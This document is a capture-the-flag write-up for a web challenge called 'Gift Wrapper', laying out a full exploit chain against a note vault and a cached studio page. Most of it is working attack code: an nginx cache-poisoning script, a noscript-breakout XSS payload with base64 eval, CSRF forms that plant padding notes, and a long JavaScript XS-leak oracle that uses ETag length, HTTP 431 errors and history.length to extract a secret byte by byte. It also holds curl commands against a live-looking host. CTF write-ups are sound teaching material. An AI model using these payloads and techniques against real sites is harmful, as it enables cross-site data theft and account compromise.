# Gift Wrapper

## Summary

flag is a note in the reviewer's private vault, typed at the start of every visit (services/bot/bot.js:85-91) on `http://vault:3000`, while the page it reviews lives on `http://cache:8080`. different host, different site, and the vault never shows its notes to the studio. it took two bugs. the nginx cache in front of the studio forgets the query string, so the preview i render once is what the reviewer gets on `/studio?team=T`, and that preview escapes its `<noscript>` and runs js on the studio origin. from there the vault search leaks one bit per query through the length of its ETag, a padded url turns that byte into a 431, and history.length reads the 431 from another site. each bit goes out through /drop

## Code analysis

i started with the bot, everything else has to fit what it accepts. shape.js:8-11 only takes `http://cache:8080/studio?team=<x>` with a single `team` param, and bot.js:94-96 opens it 2 s after the flag note is saved, then stays 110 s (docker-compose.yml:69)

who serves that page? the cache, with this key (services/cache/nginx.conf:67-71)

```nginx
proxy_cache_key        "$host|$uri|$scope|$rscflag";
proxy_no_cache         $team_nocache;
proxy_cache_bypass     $team_nocache;
proxy_cache_valid      200 3600s;
proxy_ignore_headers   Cache-Control Expires Vary;
```

no query string in `$uri`, and `$scope` is just the team arg when it matches the map (nginx.conf:16-19). `/studio?team=T&html=<anything>` and `/studio?team=T` land on the same entry for one hour, which means the first GET with my html decides what everybody gets after

then i followed the html param, app/studio/page.js:10-11 reads it and it lands at page.js:38

```js
const raw = String(searchParams?.html ?? '').slice(0, 4096);
const preview = reject(raw) ? '' : render(clean(raw));
```

```jsx
<noscript dangerouslySetInnerHTML={{ __html: preview }} />
```

reject() is four regexes on the raw string (lib/guard.js:1), `<script`, `javascript:`, `data:text/html`, `<iframe`, that's all. clean() is DOMPurify with the default config (lib/sanitize.js:8). the odd one is render(), it serializes the fragment back by hand (lib/markup.js:4)

```js
const attrs = (n) => Array.from(n.attributes || []).map((a) => `${a.name}="${a.value}"`).join(' ');
```

and it prints attribute values without escaping. for DOMPurify an alt is just text, a `</noscript><svg onload=...>` inside it is harmless, and markup.js puts it back raw. in a browser with scripting on, a noscript holds raw text up to the first `</noscript>`, which is mine, and whatever comes after is parsed as markup, outside the noscript

why svg and not the usual `<img src=x onerror>`? the RSC payload of the page knows a single noscript child in div.wrap-preview, React drops my extra nodes when it hydrates, and an img only fires onerror once the request for /x has failed. `<svg onload>` fires while the parser builds it, before any script of the page runs

![noscript breakout in the studio source](img/gift-wrapper/screen1.png)

first frame, the server html: my alt closes the noscript and the svg is outside. second frame, the RSC payload, a single noscript child with dangerouslySetInnerHTML, which is why the img loses

now the vault. one route renders the notes of the session, filtered by a substring (services/vault/index.js:164-167)

```js
app.get("/", (req, res) => {
  const { query = "" } = req.query;
  const notes = getNotes(req.session.id).filter((note) => note.includes(query));
  res.render("index", { notes });
});
```

every match adds one escaped `<li>` (views/index.ejs:27-28), a search that hits the flag note comes back longer than one that doesn't

![vault search filtering the notes](img/gift-wrapper/screen2.png)

how do i see a body length from another site? Express puts a weak ETag on res.render, and jshttp/etag writes the size in hex, `W/"<len hex>-<hash>"`. past 0xfff the size takes one more digit and the header grows by one byte. one byte isn't much, except it comes back in the If-None-Match of the next navigation to the same url, and the vault has a header limit (services/vault/Dockerfile:12)

```dockerfile
CMD ["node", "--max-http-header-size=16384", "index.js"]
```

node counts the request line too, which means a url padded right under the limit goes through with a 3-digit ETag and gets a 431 with a 4-digit one.

```bash
~ ❯ curl -s -c jar.txt -b jar.txt -o /dev/null --data-urlencode 'note=wrapped-2026' http://136.71.2.216:6013/new
~ ❯ for s in 1024 1024 221; do curl -s -c jar.txt -b jar.txt -o /dev/null --data-urlencode "note=wrapped|wrappex|$(printf '%*s' $((s-16)) '' | tr ' ' -)" http://136.71.2.216:6013/new; done
~ ❯ curl -s -b jar.txt -D - -o /dev/null 'http://136.71.2.216:6013/?query=wrappex' | grep -iE 'content-length|etag'
Content-Length: 4080
ETag: W/"ff0-rrXrA5PMkulIHH1X4CbE4YHQrv4"
~ ❯ curl -s -b jar.txt -D - -o /dev/null 'http://136.71.2.216:6013/?query=wrapped' | grep -iE 'content-length|etag'
Content-Length: 4117
ETag: W/"1015-QMO0kQ6UF3IF49e6vYh1AYX82CE"
~ ❯ P=$(printf '%*s' 16109 '' | tr ' ' x)
~ ❯ curl -s -b jar.txt -o /dev/null -w '%{http_code}\n' -H 'If-None-Match: W/"ff0-rrXrA5PMkulIHH1X4CbE4YHQrv4"' "http://136.71.2.216:6013/?query=wrappex&p=$P"
304
~ ❯ curl -s -b jar.txt -o /dev/null -w '%{http_code}\n' -H 'If-None-Match: W/"1015-QMO0kQ6UF3IF49e6vYh1AYX82CE"' "http://136.71.2.216:6013/?query=wrapped&p=$P"
431
```

16109 only holds for this session though. the cookie value is signed and url-encoded, a `+` or `/` in the signature comes out as `%2B` or `%2F`, its length moves from one session to another, my js has to find the threshold inside the visit

padding notes have to sit in the bot's session, which means CSRF on POST /new (index.js:170-173, 1024 chars per note). and SameSite? none on the session cookie (index.js:156-161), Chrome treats it as Lax, except a cookie set less than two minutes ago still rides along on a top-level cross-site POST. the bot creates it at page1.goto (bot.js:86) and leaves 112 s later, all inside the window. careful to point the forms at a popup though, not an iframe

how does a bit get out? the bot sits on an internal network (`internal: true` on the backend network, docker-compose.yml:18-19), and the studio has /drop (app/drop/route.js:7-17), a POST stores a text under a signed token and a GET reads it back. any /studio page prints a signed token in its form, and one slot keeps 4096 bytes for 10 min (lib/store.js:5-6, 22)

## Exploitation

whole chain, from the reviewer's side

1. the bot opens `http://cache:8080/studio?team=T`, the cache serves my page
2. `<svg onload>` runs stage 1, which reads stage 2 from a /drop slot and evals it
3. stage 2 posts the padding notes to the vault with forms in popups, then probes the vault from 8 popups at once
4. each step writes `{known, thr, ev}` to a second /drop slot, which i poll from outside

`$host` comes first in the key. the bot asks for `cache:8080`, nginx drops the port in `$host`, the entry it reads is `cache|/studio|T|0`, and my poisoning GET has to carry `Host: cache:8080` too. can i pick that Host from outside? yes, the ingress is a plain stream proxy (services/ingress/nginx.conf:4-6), whatever Host i write on the socket is what the cache sees. poison.py does the GET with the html, then reads the entry back

```python
import socket, base64, sys
from urllib.parse import urlencode

team, code, rep = sys.argv[1:4]

def get(path):
    s = socket.create_connection(("136.71.2.216", 6012))
    s.sendall(f"GET {path} HTTP/1.0\r\nHost: cache:8080\r\n\r\n".encode())
    d = b""
    while c := s.recv(65536):
        d += c
    h, _, b = d.partition(b"\r\n\r\n")
    x = [l.split(b":", 1)[1].strip().lower() for l in h.split(b"\r\n") if l.lower().startswith(b"x-cache-status")]
    return (x or [b"-"])[0].decode(), b"<svg onload=" in b

s1 = ("window.CFG={vault:'http://vault:3000',known:'flag{',report:s=>fetch('/drop?t=%s',{method:'POST',body:s})};"
      "fetch('/drop?t=%s').then(r=>r.text()).then(c=>(0,eval)(c))") % (rep, code)
html = "<img alt='</noscript><svg onload=\"eval(atob(`%s`))\">'>" % base64.b64encode(s1.encode()).decode()
print(get("/studio?" + urlencode({"team": team, "html": html})))
print(get("/studio?team=" + team))
```

decoded, the base64 in the onload is stage 1

```js
window.CFG={vault:'http://vault:3000',known:'flag{',report:s=>fetch('/drop?t=REP',{method:'POST',body:s})};fetch('/drop?t=CODE').then(r=>r.text()).then(c=>(0,eval)(c))
```

stage 2 is the oracle. what does a probe look like? one popup, about:blank, the padded url twice, about:blank again, and the history.length delta at the end. a 431 on the second load of the same url replaces the history entry instead of pushing one, Chromium does that for a failed navigation to the same url. +2 on a hit, +3 on a miss

padding is the fiddly part. every query of a round has to see the same body, so each padding note holds all the candidates of the round, `S+c` joined by `\x01` (S is the last 8 known chars), plus `\x01` filler up to the right size. a query `S+c` then matches all the padding notes and only them, whatever c is, and the flag note only when c is the next char. a miss sits at 4080 bytes, under 0xfff with some margin, and a hit adds at least 25 bytes plus the flag

every batch carries two controls, `S` that must hit and `S+\x01` that must miss. one of them lies and the batch is thrown away, threshold searched again, and a candidate that hits gets probed a second time before it counts. for the threshold, 8 url lengths at once, and the bracket shrinks round after round until it's one byte wide

```js
(async () => {
  const C = Object.assign({
    vault: 'http://vault:3000', known: 'flag{', K: 8, k: 8, d1: 120, d2: 160,
    L0: 1736, target: 4080, csrfWait: 250, uLo: 15000, uHi: 16420, maxMs: 104000,
  }, CFG);
  const t0 = Date.now();
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const SEP = '\x01';
  const G1 = '_abcdefghijklmnopqrstuvwxyz0123456789}ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const G2 = Array.from({ length: 95 }, (_, i) => String.fromCharCode(32 + i)).filter((c) => !G1.includes(c)).join('');
  const esc = (s) => s.replace(/[&<>"']/g, (m) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&#34;', "'": '&#39;' })[m]);
  const blen = (s) => new TextEncoder().encode(esc(s)).length;

  let known = C.known;
  const st = { known, thr: null, ev: [] };
  const rep = (e) => {
    if (e) { st.ev.push(e); if (st.ev.length > 8) st.ev.shift(); }
    st.known = known; st.t = Date.now() - t0;
    try { C.report(JSON.stringify(st)); } catch (x) {}
  };

  let n = 0;
  const pops = {};
  const post = (note) => {
    const name = 'csrf' + (n++ % 6);
    const f = document.createElement('form');
    f.method = 'POST'; f.action = C.vault + '/new'; f.target = name; f.acceptCharset = 'utf-8';
    const t = document.createElement('textarea');
    t.name = 'note'; t.value = note; f.appendChild(t);
    document.body.appendChild(f);
    if (!pops[name] || pops[name].closed) pops[name] = open('about:blank', name);
    f.submit(); f.remove();
  };

  const pad = async (S, chars) => {
    const ent = [...chars].map((c) => S + c).join(SEP) + SEP;
    const E = blen(ent);
    for (let k = 1; k <= 8; k++) {
      const R = C.target - C.L0 - 25 * k;
      if (R >= k * E && R <= k * 1024) {
        let left = R;
        for (let i = 0; i < k; i++) {
          const sz = i === k - 1 ? left : Math.min(1024, left - (k - 1 - i) * E);
          post(ent + SEP.repeat(sz - E));
          left -= sz;
        }
        return k;
      }
    }
    throw new Error('cannot pad');
  };

  const wins = [];
  const win = (i) => {
    if (!wins[i] || wins[i].closed) wins[i] = open('about:blank', 'o' + i);
    return wins[i];
  };
  const hl = (w) => { try { return w.history.length; } catch (e) { return -1; } };
  const home = async (w, ms = 3000) => {
    const end = Date.now() + ms;
    while (Date.now() < end) { if (hl(w) >= 0) { try { if (w.location.href === 'about:blank') return true; } catch (e) {} } await sleep(10); }
    return false;
  };
  const away = async (w, ms = 3000) => {
    const end = Date.now() + ms;
    while (Date.now() < end) { try { void w.location.href; } catch (e) { return true; } await sleep(5); }
    return false;
  };
  const url = (q, U) => {
    const head = C.vault + '/?' + new URLSearchParams({ query: q }).toString() + '&p=';
    return head + Math.random().toString(36).slice(2, 12).padEnd(10, '0') + 'x'.repeat(Math.max(0, U - head.length - 10));
  };
  const probe = async (i, q, U) => {
    let w = win(i);
    if (!(await home(w))) { try { w.close(); } catch (e) {} wins[i] = null; w = win(i); await home(w); }
    if (hl(w) > 40) { w.close(); wins[i] = null; w = win(i); await home(w); }
    const u = url(q, U);
    const a = hl(w);
    w.location = u;
    await away(w);
    await sleep(C.d1);
    w.location = u;
    await sleep(C.d2);
    w.location = 'about:blank';
    await home(w);
    return { q, d: hl(w) - a };
  };
  const batch = (qs, U) => Promise.all(qs.map((q, i) => probe(i, q, U)));

  const calib = async (S) => {
    let lo = C.uLo, hi = C.uHi;
    while (hi - lo > 1) {
      const step = (hi - lo) / (C.K + 1);
      const Us = Array.from({ length: C.K }, (_, i) => Math.round(lo + step * (i + 1))).filter((u, i, a) => u > lo && u < hi && a.indexOf(u) === i);
      const rr = await Promise.all(Us.map((u, i) => probe(i, S + SEP, u)));
      let nlo = lo, nhi = hi;
      for (let i = 0; i < Us.length; i++) if (rr[i].d === 3) nlo = Math.max(nlo, Us[i]);
      for (let i = Us.length - 1; i >= 0; i--) if (rr[i].d === 2 && Us[i] > nlo) nhi = Math.min(nhi, Us[i]);
      rep({ cal: Us.map((u, i) => u + ':' + rr[i].d).join(',') });
      if (nlo === lo && nhi === hi) return null;
      lo = nlo; hi = nhi;
    }
    return lo;
  };

  const done = {};
  const ready = async (S, g) => {
    if (done[S + '|' + g]) return;
    done[S + '|' + g] = 1;
    await pad(S, g === 1 ? G1 : G2);
    await sleep(C.csrfWait);
  };

  try {
    let S = known.slice(-C.k);
    await ready(S, 1);
    let U = await calib(S);
    st.thr = U; rep({ thr: U });
    if (!U) { rep({ err: 'calib failed' }); return; }
    while (Date.now() - t0 < C.maxMs) {
      S = known.slice(-C.k);
      let found = null;
      for (const g of [1, 2]) {
        await ready(S, g);
        const chars = [...(g === 1 ? G1 : G2)];
        for (let j = 0; j < chars.length && !found; j += C.K - 2) {
          const cand = chars.slice(j, j + C.K - 2);
          const r = await batch([S, S + SEP, ...cand.map((c) => S + c)], U);
          if (r[0].d !== 2 || r[1].d !== 3) {
            rep({ bad: r.map((x) => x.d).join('') });
            const nu = await calib(S); if (nu) { U = nu; st.thr = U; }
            j -= C.K - 2; continue;
          }
          for (const c of cand.filter((c, i) => r[i + 2].d === 2)) {
            const v = await batch([S + c, S + SEP], U);
            if (v[0].d === 2 && v[1].d === 3) { found = c; break; }
          }
        }
        if (found) break;
      }
      if (!found) { rep({ end: 'no char' }); break; }
      known += found;
      rep();
      if (found === '}') { rep({ done: 1 }); break; }
    }
  } catch (e) {
    rep({ err: String(e) });
  }
})();
```

5.6 KB, too big for a 4096-byte slot, so it goes minified (3.4 KB), and stage 1 stays a few hundred bytes inside the 4096 of the html param. G1 holds the usual flag charset and G2 the rest of the printable ascii, `}` comes out as a hit like any char and `done:1` is only written then. d1 and d2 are the two waits between the navigations, 120 and 160 ms are enough here, and a 110 s visit gives around 30 chars, more than the flag needs

## Steps to reproduce

1. two signed tokens from /studio, one slot for stage 2, one for the results, and the oracle minified into the first slot

```bash
~ ❯ CODE=$(curl -s http://136.71.2.216:6012/studio | grep -oE 'value="[A-Za-z0-9_-]{32}"' | cut -d'"' -f2)
~ ❯ REP=$(curl -s http://136.71.2.216:6012/studio | grep -oE 'value="[A-Za-z0-9_-]{32}"' | cut -d'"' -f2)
~ ❯ npx terser oracle.js -c -m --toplevel -o oracle.min.js
~ ❯ curl -s -o /dev/null -w '%{http_code}\n' "http://136.71.2.216:6012/drop?t=$CODE" --data-binary @oracle.min.js
200
```

a slot lives 10 min after the last POST, re-post it while the visit waits in the queue

2. the entry the bot will read, any unused team name

```bash
~ ❯ python3 poison.py "$TEAM" "$CODE" "$REP"
('miss', True)
('hit', True)
```

first GET stores my page, the second comes out of the cache with the svg in it

3. the reviewer on that url

```bash
~ ❯ curl -s http://136.71.2.216:6012/api/report -H 'Content-Type: application/json' -d "{\"url\":\"http://cache:8080/studio?team=$TEAM\"}"
{"ok":true,"queued":true,"ahead":61,"active":8,"etaSeconds":1026}
```

a 429 "queue is full" doesn't eat the team budget, admit() runs before charge() (bot.js:269-274), wait and send again

4. once the visit starts, poll the results slot until `done`

```bash
~ ❯ curl -s "http://136.71.2.216:6012/drop?t=$REP"
{"known":"flag{...}","thr":15852,"ev":[{"cal":"15158:3,15316:3,15473:3,15631:3,15789:3,15947:2,16104:2,16262:2"},{"cal":"15807:3,15824:3,15842:3,15859:2,15877:2,15894:2,15912:2,15929:2"},{"cal":"15844:3,15846:3,15848:3,15850:3,15851:3,15853:2,15855:2,15857:2"},{"cal":"15852:3"},{"thr":15852},{"done":1}],"t":31575}
```

each `cal` line is one round of the threshold search, url length and history delta, until 15852 goes through and 15853 gets the 431, and `t` is in ms since the page opened
